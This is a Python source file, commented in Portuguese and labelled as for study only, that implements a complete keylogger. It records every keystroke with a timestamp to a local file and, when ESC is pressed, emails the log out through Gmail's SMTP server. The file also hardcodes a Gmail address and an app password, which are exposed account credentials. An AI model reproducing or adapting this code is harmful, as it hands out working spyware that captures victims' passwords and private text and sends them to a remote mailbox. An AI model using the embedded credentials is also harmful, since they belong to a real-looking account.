import smtplib
from email.mime.text import MIMEText
from datetime import datetime
from pynput import keyboard

# -----------------------------------------
# CONFIGURAÇÕES DO E-MAIL (somente estudo)
# -----------------------------------------
SMTP_SERVER = "smtp.gmail.com"
SMTP_PORT = 587
EMAIL_USER = "cybersantander6@gmail.com"
EMAIL_PASS = "iphdhcjgqgsspjvx"  # senha de app do Google

# -----------------------------------------
# ARQUIVO DO KEYLOGGER
# -----------------------------------------
LOG_FILE = datetime.now().strftime("keylog_%d-%m-%Y_%H-%M.txt")

def write_to_file(text):
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(text)

# -----------------------------------------
# FUNÇÃO PARA ENVIAR O ARQUIVO POR E-MAIL
# -----------------------------------------
def enviar_email_arquivo():
    try:
        with open(LOG_FILE, "r", encoding="utf-8") as f:
            corpo = f.read()
    except FileNotFoundError:
        corpo = "Nenhum log encontrado."

    msg = MIMEText(corpo, "plain", "utf-8")
    msg["From"] = EMAIL_USER
    msg["To"] = EMAIL_USER
    msg["Subject"] = f"Logs capturados - {LOG_FILE}"

    try:
        with smtplib.SMTP(SMTP_SERVER, SMTP_PORT) as server:
            server.starttls()
            server.login(EMAIL_USER, EMAIL_PASS)
            server.send_message(msg)
        print("📩 Logs enviados com sucesso!")
    except Exception as e:
        print(f"Erro ao enviar e-mail: {e}")

# -----------------------------------------
# LÓGICA DO KEYLOGGER
# -----------------------------------------
def on_press(key):
    key_str = None

    try:
        if key.char is not None:
            key_str = key.char
    except:
        pass

    if key_str is None and hasattr(key, "vk"):
        if 96 <= key.vk <= 105:
            key_str = str(key.vk - 96)
        else:
            key_str = f"[Key{key.vk}]"

    if key_str is None:
        key_str = f"[{key}]"

    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    linha = f"[{timestamp}] {key_str}"

    print(linha)
    write_to_file(linha + "\n")

def on_release(key):
    if key == keyboard.Key.esc:
        write_to_file("\n[ESC pressionado - encerrando]\n")
        enviar_email_arquivo()  # envia o log ao finalizar
        return False

# -----------------------------------------
# INICIAR O KEYLOGGER
# -----------------------------------------
print("⏺ Capturando teclas... Pressione ESC para encerrar e enviar o log.")
with keyboard.Listener(on_press=on_press, on_release=on_release) as listener:
    listener.join()
